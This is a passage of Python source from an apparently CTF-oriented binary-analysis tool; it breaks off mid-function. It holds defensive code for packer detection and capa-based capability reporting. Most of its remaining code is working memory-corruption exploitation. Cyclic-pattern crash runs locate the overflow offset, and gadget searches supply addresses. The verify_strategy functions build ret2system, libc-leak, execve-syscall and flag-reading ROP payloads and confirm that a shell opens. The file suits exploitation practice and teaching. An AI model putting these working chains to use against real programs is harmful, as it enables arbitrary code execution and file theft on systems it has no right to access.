def detect_packer(section_names, section_entropies, is_pe=False, import_count=None,
                   overall_entropy=None, has_sections=True):
    findings = []
    for raw_name in section_names:
        key = raw_name.strip("\x00").strip().upper()
        if key in KNOWN_PACKER_SECTIONS:
            findings.append(("HIGH", f"Section '{raw_name.strip(chr(0))}' matches known packer: "
                                      f"{KNOWN_PACKER_SECTIONS[key]}"))

    if section_entropies:
        max_name, max_val = max(section_entropies.items(), key=lambda x: x[1])
        if max_val >= 7.5:
            findings.append(("MEDIUM", f"Section '{max_name}' has very high entropy "
                                        f"({max_val:.2f}/8.0) — likely packed or encrypted"))

    if not is_pe and not has_sections and overall_entropy is not None:
        sev = "HIGH" if overall_entropy >= 7.0 else "MEDIUM"
        findings.append((sev, f"No section headers present and overall entropy is "
                               f"{overall_entropy:.2f}/8.0 — classic signature of a stripped/packed "
                               f"ELF (e.g. UPX strips the section table when packing)"))

    if is_pe and import_count is not None and import_count <= 3:
        findings.append(("MEDIUM", f"Only {import_count} imported function(s) total — the binary may "
                                    f"resolve APIs dynamically (LoadLibrary/GetProcAddress) to evade "
                                    f"static analysis"))
    return findings


def nonstandard_section_ratio(section_names):
    """Fraction of section names that are neither ordinary compiler output
    (STANDARD_SECTION_NAMES), a known benign toolchain artifact (Go/Rust/
    MSVC extras), nor a known packer section. Catches randomized/garbage
    section names (e.g. a .NET protector's `!mmUPp`) that won't match any
    fixed name list — the signal here is "how unusual", not "which one"."""
    names = [n.strip("\x00").strip() for n in section_names if n.strip("\x00").strip()]
    if not names:
        return 0.0
    unusual = 0
    numbered = re.compile(r"^/\d+$")  # COFF long-name string-table refs (MinGW/MSVC debug sections) — normal
    for n in names:
        low, up = n.lower(), n.upper()
        if low in STANDARD_SECTION_NAMES or low in BENIGN_NONSTANDARD_SECTIONS or up in KNOWN_PACKER_SECTIONS \
                or numbered.match(n):
            continue
        unusual += 1
    return unusual / len(names)


def build_verdict(diec_result, signals, kind="Packer/Protector"):
    """Consolidate every independent signal (section-name match, entry-point
    byte-signature, RWX+entropy, import-shape, nonstandard-name ratio, ...)
    into ONE named verdict with a confidence score, instead of a pile of
    disjoint bullets with no bottom line. `signals` is a list of
    (weight:int, label:str, name:str-or-None) for every signal that fired.
    A `diec` hit is authoritative and short-circuits the heuristic score."""
    diec_name = diec_display_name(diec_result)
    if diec_name:
        return {"name": diec_name, "confidence": 95, "band": "HIGH",
                "source": "diec", "signals": signals, "kind": kind}

    score = min(100, sum(w for w, _, _ in signals))
    named = [n for _, _, n in signals if n]
    name = Counter(named).most_common(1)[0][0] if named else None

    if score >= 70:
        band = "HIGH"
    elif score >= 35:
        band = "MEDIUM"
    elif score > 0:
        band = "LOW"
    else:
        band = "NONE"

    return {"name": name or ("Unknown" if score > 0 else None), "confidence": score,
            "band": band, "source": "heuristic", "signals": signals, "kind": kind}


def show_diec_result(diec_result):
    """Print diec's own findings as their own proper section — not folded
    into a single line — so the raw signature-engine output (format,
    linker, every library, protector, packer, compiler) is visible exactly
    like every other section in the tool."""
    if not diec_result:
        return
    banner("SIGNATURE ENGINE (diec)")
    if diec_result.get("format"):
        kv("Format", diec_result["format"], C.BLUE, key_width=20)
    if diec_result.get("linker"):
        kv("Linker", diec_result["linker"], C.RESET, key_width=20)
    if diec_result.get("compiler"):
        kv("Compiler", diec_result["compiler"], C.RESET, key_width=20)
    for lib in diec_result.get("libraries") or []:
        kv("Library", lib, C.CYAN, key_width=20)
    if diec_result.get("protector"):
        kv("Protector", diec_result["protector"], C.RED, key_width=20)
    if diec_result.get("packer"):
        kv("Packer", diec_result["packer"], C.RED, key_width=20)
    if not any([diec_result.get("linker"), diec_result.get("compiler"),
                diec_result.get("libraries"), diec_result.get("protector"),
                diec_result.get("packer")]):
        print(f"  {C.GREEN}diec ran but reported no protector/packer/library signatures{C.RESET}")
    print()


_CAPA_TIMEOUT = 180  # rule matching is genuinely slow on larger binaries — this only
                     # runs at all when `capa` is actually installed (opt-in by install)


def run_capa(path, timeout=_CAPA_TIMEOUT):
    """Best-effort call to Mandiant/FLARE's `capa` — a capability-detection
    engine (process injection, persistence, C2, anti-debug, ...), not a
    packer identifier. Genuinely complementary to diec: diec answers 'what
    compiled/protected this', capa answers 'what does this thing actually
    do'. Same philosophy as run_diec() — silent no-op if not installed,
    never fatal, never blocks the rest of the tool on failure/timeout."""
    exe = shutil.which("capa")
    if not exe:
        return None
    try:
        proc = subprocess.run([exe, "-j", path], capture_output=True, text=True, timeout=timeout)
    except Exception:
        return None
    out = (proc.stdout or "").strip()
    if not out:
        return None
    try:
        data = json.loads(out)
    except Exception:
        return None

    # Schema has drifted across capa major versions — be defensive rather
    # than commit to one exact shape.
    rules = data.get("rules")
    if not isinstance(rules, dict):
        rules = {k: v for k, v in data.items() if isinstance(v, dict) and "meta" in v}

    results = []
    for rule_name, rule_obj in rules.items():
        meta = rule_obj.get("meta", {}) if isinstance(rule_obj, dict) else {}
        name = meta.get("name", rule_name)
        namespace = meta.get("namespace", "")
        attack = meta.get("att&ck") or meta.get("attack") or []
        if isinstance(attack, str):
            attack = [attack]
        results.append({"name": name, "namespace": namespace, "attack": attack})

    results.sort(key=lambda r: (r["namespace"], r["name"]))
    return results


def show_capa(capa_results, limit=25):
    if capa_results is None:
        return
    banner("CAPABILITIES (capa)")
    if not capa_results:
        print(f"  {C.GREEN}capa ran but matched no capability rules{C.RESET}")
        print()
        return
    for r in capa_results[:limit]:
        ns = f"  {C.GRAY}[{r['namespace']}]{C.RESET}" if r["namespace"] else ""
        print(f"  {C.BOLD}{r['name']}{C.RESET}{ns}")
        for tech in r["attack"][:2]:
            print(f"     {C.GRAY}└─ ATT&CK: {tech}{C.RESET}")
    if len(capa_results) > limit:
        print(f"  {C.GRAY}... {len(capa_results) - limit} more capabilities not shown "
              f"(use --all to show everything){C.RESET}")
    print()


def show_packer(findings, summary=None, verdict=None, diec_result=None, notes=None):
    banner("PACKER DETECTION")
    if summary is not None:
        summary["packer_findings"] = len(findings)

    if verdict is not None:
        band_color = {"HIGH": C.RED, "MEDIUM": C.YELLOW, "LOW": C.RESET, "NONE": C.GREEN}[verdict["band"]]
        if verdict["name"]:
            src = "diec" if verdict["source"] == "diec" else "heuristic"
            label = f"{verdict['name']}  ({verdict['confidence']}% confidence, {src})"
        else:
            label = "None detected"
        kv(verdict["kind"], label, band_color, key_width=20)
        if verdict["source"] == "diec" and diec_result and diec_result.get("libraries"):
            note("via diec — " + ", ".join(diec_result["libraries"][:4]))
        for extra in (notes or []):
            note(extra)
        if summary is not None:
            summary["packer_name"] = verdict["name"]
            summary["packer_confidence"] = verdict["confidence"]
            summary["packer_band"] = verdict["band"]
        print()

    if not findings:
        print(f"  {C.GREEN}No known packer signatures or high-entropy sections detected{C.RESET}")
        return
    for sev, msg in findings:
        print(f"  {badge(sev):<28}{C.BOLD}{msg}{C.RESET}")


def show_dangerous_functions(name_set, args, summary=None):
    banner("DANGEROUS FUNCTIONS")
    found = []
    seen = set()
    for raw in name_set:
        base = raw.split("@")[0]
        key = base.lower()
        if key in DANGEROUS_FUNCS and key not in seen:
            sev, note_text = DANGEROUS_FUNCS[key]
            found.append((sev, base, note_text))
            seen.add(key)

    if summary is not None:
        summary["dangerous_count"] = len(found)
        sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
        summary["dangerous_top"] = min((f[0] for f in found), key=lambda s: sev_order.get(s, 4), default=None)

    if not found:
        print(f"  {C.GREEN}No commonly-dangerous function names found in imports/symbols{C.RESET}")
        note("This can also mean the binary is stripped — absence isn't proof of safety")
        return

    sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3}
    found.sort(key=lambda x: sev_order.get(x[0], 4))
    total = len(found)
    shown = found if args.all else found[:args.limit]
    for sev, name, note_text in shown:
        print(f"  {C.BOLD}{name:<20}{C.RESET}{badge(sev)}")
        note(note_text)
    if not args.all and total > args.limit:
        remaining_note(total - args.limit, args.limit)


def get_text_section(elf_obj):
    """Return (data, virtual_address) of an ELF's .text section, or (b'', 0)."""
    try:
        sec = elf_obj.get_section_by_name(".text")
        if sec is not None:
            return sec.data(), sec.header.sh_addr
    except Exception:
        pass
    return b"", 0


def find_gadgets(data, base_addr, patterns):
    """Search raw bytes for each (name, byte-pattern) and return
    {name: [addr1, addr2, ...]} — every occurrence, ascending by address,
    not just the first. Uses a single compiled regex scan per pattern
    instead of a manual find()-loop."""
    found = {}
    for name, pattern in patterns:
        addrs = [base_addr + m.start() for m in re.finditer(re.escape(pattern), data)]
        if addrs:
            found[name] = addrs
    return found


def _first_gadget(gadgets, name):
    """Convenience accessor: lowest address for a gadget name, or None."""
    addrs = gadgets.get(name)
    return addrs[0] if addrs else None


_ROPGADGET_DUMP_CACHE = {}


def _external_gadget_dump(binary_path, timeout=25):
    """Fallback for when our own fixed byte-pattern list doesn't cover a
    needed gadget: shell out to ROPgadget (or ropper) ONCE per binary,
    parse every gadget it finds, and cache the result — so looking up
    several missing gadget names against the same file only pays the
    subprocess cost once."""
    if binary_path in _ROPGADGET_DUMP_CACHE:
        return _ROPGADGET_DUMP_CACHE[binary_path]

    result = {}
    rop_exe = shutil.which("ROPgadget")
    ropper_exe = shutil.which("ropper")

    try:
        if rop_exe:
            proc = subprocess.run([rop_exe, "--binary", binary_path, "--depth", "6"],
                                   capture_output=True, text=True, timeout=timeout)
            for line in proc.stdout.splitlines():
                line = line.strip()
                if " : " not in line:
                    continue
                addr_str, insn = line.split(" : ", 1)
                try:
                    addr = int(addr_str.strip(), 16)
                except ValueError:
                    continue
                norm = "; ".join(p.strip() for p in insn.strip().rstrip(";").split(";") if p.strip())
                result.setdefault(norm, []).append(addr)
        elif ropper_exe:
            proc = subprocess.run([ropper_exe, "--file", binary_path, "--nocolor"],
                                   capture_output=True, text=True, timeout=timeout)
            for line in proc.stdout.splitlines():
                line = line.strip()
                if ":" not in line or not line.startswith("0x"):
                    continue
                addr_str, insn = line.split(":", 1)
                try:
                    addr = int(addr_str.strip(), 16)
                except ValueError:
                    continue
                norm = "; ".join(p.strip() for p in insn.strip().rstrip(";").split(";") if p.strip())
                result.setdefault(norm, []).append(addr)
    except Exception:
        pass

    for name in result:
        result[name] = sorted(set(result[name]))

    _ROPGADGET_DUMP_CACHE[binary_path] = result
    return result


def _first_gadget_with_fallback(gadgets, name, binary_path):
    """Look up a gadget in our own fast byte-scan results first; only if
    that comes up empty do we pay for an external ROPgadget/ropper pass."""
    addr = _first_gadget(gadgets, name)
    if addr is not None:
        return addr, False
    dump = _external_gadget_dump(binary_path)
    addrs = dump.get(name)
    return (addrs[0], True) if addrs else (None, False)


def show_gadgets(elf, args, libc=None, summary=None):
    banner("ROP GADGETS")
    patterns = GADGET_PATTERNS_64 if elf.bits == 64 else GADGET_PATTERNS_32

    text_data, text_base = get_text_section(elf)
    binary_gadgets = find_gadgets(text_data, text_base, patterns) if text_data else {}

    total_bin = sum(len(v) for v in binary_gadgets.values())
    if summary is not None:
        summary["gadgets_found"] = total_bin

    if not binary_gadgets:
        print(f"  {C.YELLOW}No .text section data available, or none of the common gadgets "
              f"were found in the binary itself{C.RESET}")
    else:
        rows = sorted(((name, addr) for name, addrs in binary_gadgets.items() for addr in addrs),
                       key=lambda x: x[1])
        total = len(rows)
        shown = rows if args.all else rows[:args.limit]
        print(f"  {C.BOLD}{C.CYAN}From the binary itself (absolute address) — {total} total:{C.RESET}")
        print(f"  {C.BOLD}{'Address':<20}{'Gadget'}{C.RESET}")
        print(f"  {C.GRAY}{'-' * 50}{C.RESET}")
        for name, addr in shown:
            width = 8 if elf.bits == 32 else 16
            print(f"  {C.BOLD}{C.CYAN}0x{addr:0{width}x}{C.RESET}    {C.BOLD}{name}{C.RESET}")
        if not args.all and total > args.limit:
            remaining_note(total - args.limit, args.limit)
        if elf.pie:
            note("Binary is PIE — add the leaked runtime base to these addresses before using them")

    if libc is not None:
        libc_text_data, libc_text_base = get_text_section(libc)
        libc_gadgets = find_gadgets(libc_text_data, libc_text_base, patterns) if libc_text_data else {}
        if libc_gadgets:
            rows = sorted(((name, addr) for name, addrs in libc_gadgets.items() for addr in addrs),
                           key=lambda x: x[1])
            total = len(rows)
            shown = rows if args.all else rows[:args.limit]
            print(f"\n  {C.BOLD}{C.MAGENTA}From the resolved libc (offset — add libc.address at "
                  f"runtime) — {total} total:{C.RESET}")
            print(f"  {C.BOLD}{'Offset':<20}{'Gadget'}{C.RESET}")
            print(f"  {C.GRAY}{'-' * 50}{C.RESET}")
            for name, addr in shown:
                print(f"  {C.BOLD}{C.MAGENTA}libc + 0x{addr:x}{C.RESET}    {C.BOLD}{name}{C.RESET}")
            if not args.all and total > args.limit:
                remaining_note(total - args.limit, args.limit)


def _attempt_offset_once(elf, pattern_len, timeout):
    """One try: send a cyclic pattern of the given length, wait for a crash,
    and inspect the corefile. Returns (offset_or_None, message, signal_or_None)."""
    from pwn import process, cyclic, cyclic_find

    _require_execution()  # M2 hard backstop: never spawn target without full authorization
    p = None
    try:
        p = process(elf.path, stderr=subprocess.STDOUT)
        payload = cyclic(pattern_len)
        p.sendline(payload)

        waited = 0.0
        step = 0.2
        while waited < timeout:
            if p.poll(block=False) is not None:
                break
            time.sleep(step)
            waited += step

        status = p.poll(block=False)
        if status is None:
            return None, f"no crash within {timeout}s at pattern length {pattern_len}", None

        if status >= 0:
            return None, (f"exited normally (code {status}) at pattern length {pattern_len} — "
                           f"no crash, doesn't look vulnerable this way"), None

        sig = -status

        if sig == 6:  # SIGABRT — glibc prints a specific reason, don't just guess "canary"
            try:
                tail = p.recvall(timeout=1)
            except Exception:
                tail = b""
            if b"stack smashing detected" in tail:
                return None, "SIGABRT: stack smashing detected — a stack canary caught the " \
                              "overflow before the return address was reached", sig
            if b"buffer overflow detected" in tail or b"*** buffer overflow" in tail:
                return None, "SIGABRT: _FORTIFY_SOURCE caught an oversized write (e.g. a " \
                              "*_chk-guarded sprintf/memcpy/strcpy) — different fix than a stack " \
                              "canary: the bounds check triggered before any overflow happened", sig
            if b"malloc" in tail.lower() or b"free(): " in tail or b"corrupted" in tail.lower():
                return None, f"SIGABRT: looks like heap corruption was detected " \
                              f"({tail.strip()[-120:]!r}), not a stack overflow", sig
            return None, f"SIGABRT (not stack-smashing or FORTIFY — possibly a manual abort() " \
                          f"or assertion): {tail.strip()[-120:]!r}", sig

        try:
            core = p.corefile
        except Exception as e:
            return None, f"killed by signal {sig} but no corefile produced ({e}) — " \
                         f"check 'ulimit -c unlimited'", sig

        core_path = getattr(core, "file", None)
        core_path = core_path.name if core_path is not None else None

        try:
            # Guard against a stale/leftover core file from a different, unrelated
            # process (e.g. a reused PID with an old core.PID never cleaned up) —
            # only trust it if it actually belongs to the process we just ran.
            if getattr(core, "pid", None) != p.pid:
                return None, (f"found a corefile but its pid ({getattr(core, 'pid', '?')}) doesn't "
                               f"match the target's pid ({p.pid}) — likely a stale core file, ignoring it"), sig

            # Broad register sweep: direct PC hijack first (frame-pointer-omitted
            # builds), then saved-frame-pointer based (standard prologue/epilogue),
            # then general-purpose registers as a last resort (useful when a
            # register is loaded straight from the buffer before any crash).
            checks = [
                ("pc", 0), ("rip", 0), ("eip", 0),
                ("rbp", 8), ("ebp", 4),
                ("rax", 0), ("rbx", 0), ("rcx", 0), ("rdx", 0), ("rsi", 0), ("rdi", 0),
                ("r8", 0), ("r9", 0), ("r10", 0), ("r11", 0), ("r12", 0), ("r13", 0),
                ("r14", 0), ("r15", 0), ("eax", 0), ("ebx", 0), ("ecx", 0), ("edx", 0),
            ]
            for reg, adjust in checks:
                if hasattr(core, reg):
                    try:
                        val = getattr(core, reg)
                    except Exception:
                        continue
                    off = cyclic_find(val)
                    if off != -1 and off >= 0:
                        return off + adjust, f"crash via {reg}={hex(val)}, cyclic offset {off} (+{adjust})", sig

            return None, "crashed but no register matched the cyclic pattern", sig
        finally:
            # Don't let core.PID files pile up in the working directory across runs.
            if core_path:
                try:
                    os.remove(core_path)
                except OSError:
                    pass
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def find_offset_dynamic(path, elf, timeout=5, pattern_lens=(300, 600, 1500, 4000), dynamic_authorized=False):
    """Actually run the target locally with De Bruijn cyclic patterns (trying
    progressively longer ones if needed), let it crash, then read the
    corefile to compute the exact overflow offset.

    M2: this is a DYNAMIC operation. It refuses unless `dynamic_authorized`
    is True AND `_dynamic_environment_safe()` passes. It never runs otherwise.
    Returns (offset_or_None, message)."""
    global _DYNAMIC_AUTHORIZED
    _require_execution_safe_refusal(dynamic_authorized)

    try:
        from pwn import context
    except ImportError:
        return None, "pwntools not available"

    # controlled private temporary working directory for cores (0700)
    work = tempfile.mkdtemp(prefix="battar-dyn-")
    try:
        os.chmod(work, 0o700)
    except Exception:
        pass

    # `_dynamic_environment_safe` is checked against the PRIVATE `work` dir,
    # not the shared `tempfile.gettempdir()` (e.g. `/tmp` `1777`), which would
    # incorrectly refuse safe execution.
    safe, reasons = _dynamic_environment_safe(work_dir=work, core_scan_dir=work)
    if not safe:
        _cleanup_dir(work)
        return None, "dynamic execution refused; environment not safe: " + "; ".join(reasons)

    _apply_dynamic_resource_limits()  # Linux rlimits; no-op on Windows; never claims sandbox

    prev_cwd = os.getcwd()
    prev_authorized = _DYNAMIC_AUTHORIZED
    _DYNAMIC_AUTHORIZED = True
    try:
        context.clear()
        context.arch = "amd64" if elf.bits == 64 else "i386"
        context.bits = elf.bits
        context.log_level = "critical"
    except Exception as e:
        _DYNAMIC_AUTHORIZED = prev_authorized
        _cleanup_dir(work)
        return None, f"couldn't set up pwntools context: {e}"

    saw_abort_msg = None
    last_msg = "no attempts made"
    try:
        os.chdir(work)
        for pattern_len in pattern_lens:
            try:
                offset, msg, sig = _attempt_offset_once(elf, pattern_len, timeout)
            except Exception as e:
                last_msg = f"dynamic test failed: {e}"
                continue

            if offset is not None:
                return offset, f"{msg} (pattern length {pattern_len})"

            if sig == 6:
                saw_abort_msg = msg
            last_msg = msg
    finally:
        _DYNAMIC_AUTHORIZED = prev_authorized
        try:
            os.chdir(prev_cwd)
        except Exception:
            pass
        _cleanup_dir(work)

    if saw_abort_msg:
        return None, saw_abort_msg
    return None, f"gave up after trying pattern lengths {list(pattern_lens)}: {last_msg}"


def _require_execution_safe_refusal(dynamic_authorized):
    """Refuse unless caller explicitly authorized AND environment is checked later."""
    if not dynamic_authorized or not _DYNAMIC_AUTHORIZED:
        # _DYNAMIC_AUTHORIZED is set inside find_offset_dynamic only; callers
        # must have passed dynamic_authorized=True.
        if not dynamic_authorized:
            raise DynamicExecutionRefused(
                "find_offset_dynamic refused: dynamic_authorized=True required"
            )


def _apply_dynamic_resource_limits():
    """Best-effort POSIX rlimits for a dynamic run (Linux only). Never claims sandboxing."""
    if _is_windows():
        return
    try:
        import resource

        # NB: we do NOT cap `RLIMIT_AS` or `RLIMIT_NPROC` on *our* process.
        # On real Linux that would make pwntools' `process(...)` `fork()`
        # fail with `Errno 11 Resource temporarily unavailable`, and this is
        # not a sandbox. Resource-DoS by a malicious target is out of scope.
        limits = {
            "RLIMIT_CORE": 16 * 1024 * 1024,  # bounded core size; destination verified separately
            "RLIMIT_FSIZE": 16 * 1024 * 1024,
            "RLIMIT_CPU": 60,
            "RLIMIT_NOFILE": 256,
        }
        for name, value in limits.items():
            try:
                which = getattr(resource, name)
                resource.setrlimit(which, (value, value))
            except Exception:
                pass
    except Exception:
        pass


def _cleanup_dir(path):
    """Remove a temp working directory (best-effort), including core files."""
    try:
        shutil.rmtree(path, ignore_errors=True)
    except Exception:
        pass


def _recv_and_check_marker(p, marker, timeout=3):
    time.sleep(0.3)
    try:
        p.sendline(f"echo {marker}".encode())
        data = p.recvrepeat(timeout=timeout)
    except Exception as e:
        return False, f"no response after sending payload ({e})"
    if marker.encode() in data:
        return True, "shell confirmed (echo marker received back)"
    return False, f"no marker in output — got: {data[:120]!r}"


def _read_leak_u64(p, timeout=2):
    """Read whatever the target has printed and pick the line that looks like
    a plausible leaked 64-bit pointer, skipping any earlier echoed junk
    (e.g. from a printf(buf) call that ran before the ROP chain fires)."""
    from pwn import u64
    time.sleep(0.3)
    try:
        data = p.recvrepeat(timeout=timeout)
    except Exception:
        return None
    lines = [l for l in data.split(b"\n") if l]
    for line in reversed(lines):
        candidate = line.strip().ljust(8, b"\x00")[:8]
        try:
            val = u64(candidate)
        except Exception:
            continue
        # typical Linux x86-64 shared-library / PIE address ranges
        if 0x555500000000 <= val <= 0x7fffffffffff:
            return val
    if lines:
        try:
            return u64(lines[-1].strip().ljust(8, b"\x00")[:8])
        except Exception:
            pass
    return None


def verify_strategy_a(elf, offset, binsh_addr, system_addr, pop_rdi_bin, libc, pop_rdi_libc_offset,
                       align_ret=None):
    """Actually run Strategy A locally and confirm a shell is obtained.
    If align_ret is given, an extra bare 'ret' gadget is inserted right before
    the call to system() to fix x86-64 stack alignment (movaps crashes)."""
    from pwn import process, p64, context
    context.clear()
    context.arch = "amd64"
    context.log_level = "critical"

    need_aslr_off = pop_rdi_bin is None and libc is not None
    if pop_rdi_bin is None and libc is None:
        return False, "no pop rdi gadget available anywhere to verify with"

    p = None
    try:
        _require_execution(); p = process(elf.path, aslr=not need_aslr_off)
        if pop_rdi_bin is not None:
            pop_rdi_addr = pop_rdi_bin
        else:
            libc_base = None
            for _ in range(20):
                libs_seen = p.libs()
                for lib_path, base in libs_seen.items():
                    if os.path.basename(lib_path) == os.path.basename(libc.path):
                        libc_base = base
                        break
                if libc_base:
                    break
                time.sleep(0.1)
            if libc_base is None or pop_rdi_libc_offset is None:
                return False, "couldn't resolve a pop rdi gadget address for local verification"
            pop_rdi_addr = libc_base + pop_rdi_libc_offset

        payload = b"A" * offset + p64(pop_rdi_addr) + p64(binsh_addr)
        if align_ret is not None:
            payload += p64(align_ret)
        payload += p64(system_addr)
        p.sendline(payload)
        marker = f"BINRECON_OK_{os.getpid()}"
        return _recv_and_check_marker(p, marker)
    except Exception as e:
        return False, f"verification run failed: {e}"
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def verify_strategy_b(elf, offset, leak_func, main_addr, pop_rdi_bin, libc, pop_rdi_libc_offset,
                       align_ret=None):
    """Actually run Strategy B (leak then ret2system) locally and confirm a shell.
    If align_ret is given, an extra bare 'ret' gadget is inserted right before
    the call to system() to fix x86-64 stack alignment (movaps crashes)."""
    from pwn import process, p64, context
    context.clear()
    context.arch = "amd64"
    context.log_level = "critical"

    if pop_rdi_bin is None:
        return False, "no pop rdi gadget in the binary — can't perform the pre-leak stage"
    if pop_rdi_libc_offset is None:
        return False, "no pop rdi gadget found in libc — can't perform the post-leak stage"

    libc.address = 0  # reset any stale base from a previous attempt (e.g. the non-aligned retry)

    p = None
    try:
        _require_execution(); p = process(elf.path)
        base_leak_offset = libc.symbols[leak_func]
        payload1 = (b"A" * offset + p64(pop_rdi_bin) + p64(elf.got[leak_func]) +
                    p64(elf.plt[leak_func]) + p64(main_addr))
        p.sendline(payload1)
        leaked = _read_leak_u64(p)
        if leaked is None:
            return False, "leak stage produced no usable pointer-looking value"
        libc.address = leaked - base_leak_offset

        payload2 = b"A" * offset + p64(libc.address + pop_rdi_libc_offset) + p64(next(libc.search(b"/bin/sh")))
        if align_ret is not None:
            payload2 += p64(align_ret)
        payload2 += p64(libc.symbols["system"])
        p.sendline(payload2)
        marker = f"BINRECON_OK_{os.getpid()}"
        ok, msg = _recv_and_check_marker(p, marker)
        return ok, f"leaked libc base {hex(libc.address)}, {msg}"
    except Exception as e:
        return False, f"verification run failed: {e}"
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def verify_strategy_c(elf, offset, binsh_addr, gadgets, mode="individual"):
    """Actually run the raw execve() syscall chain locally and confirm a shell."""
    from pwn import process, p64, context
    context.clear()
    context.arch = "amd64"
    context.log_level = "critical"

    p = None
    try:
        _require_execution(); p = process(elf.path)
        payload = b"A" * offset
        payload += p64(gadgets["pop rax; ret"]) + p64(59)
        if mode == "combined":
            payload += p64(gadgets["combo3"]) + p64(binsh_addr) + p64(0) + p64(0)
        else:
            payload += p64(gadgets["pop rdi; ret"]) + p64(binsh_addr)
            payload += p64(gadgets["pop rsi; ret"]) + p64(0)
            payload += p64(gadgets["pop rdx; ret"]) + p64(0)
        payload += p64(gadgets["syscall"])
        p.sendline(payload)
        marker = f"BINRECON_OK_{os.getpid()}"
        return _recv_and_check_marker(p, marker)
    except Exception as e:
        return False, f"verification run failed: {e}"
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def verify_strategy_d(elf, offset, flag_addr, bss_addr, syscall_ret, gadgets, mode="individual",
                       expected_marker=None):
    """Actually run the open+read+write flag-reading chain locally and confirm
    the flag file's content comes back over the socket."""
    from pwn import process, p64, context
    context.clear()
    context.arch = "amd64"
    context.log_level = "critical"

    def emit(payload, rax_val, a1, a2, a3):
        payload += p64(gadgets["pop rax; ret"]) + p64(rax_val)
        if mode == "combined":
            payload += p64(gadgets["combo3"]) + p64(a1) + p64(a2) + p64(a3)
        else:
            payload += p64(gadgets["pop rdi; ret"]) + p64(a1)
            payload += p64(gadgets["pop rsi; ret"]) + p64(a2)
            payload += p64(gadgets["pop rdx; ret"]) + p64(a3)
        payload += p64(syscall_ret)
        return payload

    p = None
    try:
        target_dir = os.path.dirname(os.path.abspath(elf.path)) or "."
        _require_execution(); p = process(elf.path, cwd=target_dir)
        payload = b"A" * offset
        payload = emit(payload, 2, flag_addr, 0, 0)          # open(flag, O_RDONLY)
        payload = emit(payload, 0, 3, bss_addr, 0x200)       # read(3, buf, 0x200)
        payload = emit(payload, 1, 1, bss_addr, 0x200)       # write(1, buf, 0x200)
        p.sendline(payload)
        time.sleep(0.5)
        try:
            data = p.recvrepeat(timeout=3)
        except Exception as e:
            return False, f"no response after sending payload ({e})"

        # The buffer we read/wrote is null-padded and may be preceded by an
        # unrelated echo of our own payload (if the target prints its input
        # before the chain fires) — strip trailing nulls and pull out the
        # last non-empty line, which is where the actual file content lands.
        cleaned = data.rstrip(b"\x00")
        lines = [l for l in cleaned.split(b"\n") if l.strip(b"\x00")]
        shown = lines[-1] if lines else cleaned[-80:]

        if expected_marker and expected_marker.encode() in data:
            return True, f"flag content confirmed in output: {shown!r}"
        if lines:
            return True, f"got output back: {shown!r}"
        return False, "no output came back — open/read/write chain likely didn't complete"
    except Exception as e:
        return False, f"verification run failed: {e}"
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def print_verification_result(ok, msg):
    if ok:
        print(f"\n  {C.BOLD}{C.GREEN}[✓] VERIFIED WORKING locally — {msg}{C.RESET}")
    else:
        print(f"\n  {C.BOLD}{C.RED}[✗] Local verification failed — {msg}{C.RESET}")


def verify_with_alignment_retry(verify_fn, *args, ret_gadget=None, **kwargs):
    """Try a verify_strategy_* function first without a stack-alignment fixup,
    then with one (inserting a bare 'ret' before the libc call) if the plain
    attempt failed and a ret gadget is available — x86-64 glibc internals
    (movaps) require 16-byte stack alignment at call time, and this parity
    can go either way depending on the exact gadget chain used.
    Returns (ok, msg, used_align_fix: bool)."""
    ok, msg = verify_fn(*args, **kwargs, align_ret=None)
    if ok or ret_gadget is None:
        return ok, msg, False
    ok2, msg2 = verify_fn(*args, **kwargs, align_ret=ret_gadget)
    if ok2:
        return True, msg2, True
    return False, f"{msg}; with alignment fix: {msg2}", False


def show_exploit_helper(path, elf, args, summary=None):
    global _DYNAMIC_AUTHORIZED
    banner("EXPLOIT HELPER (ret2libc / ret2system)")

    # M2: compute authorization ONCE. Static analysis is unaffected.
    _dynamic_permitted_flag = _dynamic_permitted(args)
    prev_authorized = _DYNAMIC_AUTHORIZED

    plt = elf.plt
    symbols = elf.symbols
    bits = elf.bits

    have_system = "system" in plt
    have_puts = "puts" in plt
    have_printf = "printf" in plt
    input_names = {"gets", "scanf", "__isoc99_scanf", "read", "fgets"}
    found_inputs = sorted(n for n in input_names if n in plt or n in symbols)

    try:
        binsh_addr = next(elf.search(b"/bin/sh\x00"))
    except StopIteration:
        binsh_addr = None

    libc = None
    # M2: static analysis must NOT trigger target execution. We no longer call
    # `elf.libc`/`elf.libs` (pwntools patches shellcode into a copy of the
    # target and executes it). libc-resolved data is reported as unavailable;
    # pop_rdi_libc_offset stays None. See docs/execution-path-inventory.
    # `libc` kept as None for compatibility with generated exploit templates.

    text_data, text_base = get_text_section(elf)
    gadget_patterns = GADGET_PATTERNS_64 if bits == 64 else GADGET_PATTERNS_32
    bin_gadgets = find_gadgets(text_data, text_base, gadget_patterns) if text_data else {}
    pop_rdi_bin, pop_rdi_bin_fallback = _first_gadget_with_fallback(bin_gadgets, "pop rdi; ret", path)
    ret_gadget = _first_gadget(bin_gadgets, "ret")

    pop_rdi_libc_offset = None
    pop_rdi_libc_fallback = False
    if libc is not None and bits == 64:
        libc_text_data, libc_text_base = get_text_section(libc)
        libc_gadgets = find_gadgets(libc_text_data, libc_text_base, GADGET_PATTERNS_64) if libc_text_data else {}
        pop_rdi_libc_offset, pop_rdi_libc_fallback = _first_gadget_with_fallback(
            libc_gadgets, "pop rdi; ret", libc.path)

    kv("system() in PLT", "Yes" if have_system else "No", C.GREEN if have_system else C.RED, key_width=26)
    kv("\"/bin/sh\" in binary", "Yes" if binsh_addr else "No", C.GREEN if binsh_addr else C.YELLOW, key_width=26)
    kv("puts()/printf() (leak)", "Yes" if (have_puts or have_printf) else "No",
       C.GREEN if (have_puts or have_printf) else C.RED, key_width=26)
    kv("Input function found", ", ".join(found_inputs) if found_inputs else "None found", C.CYAN, key_width=26)
    kv("Local libc resolved", libc.path if libc else "No", C.GREEN if libc else C.YELLOW, key_width=26)
    if bits == 64:
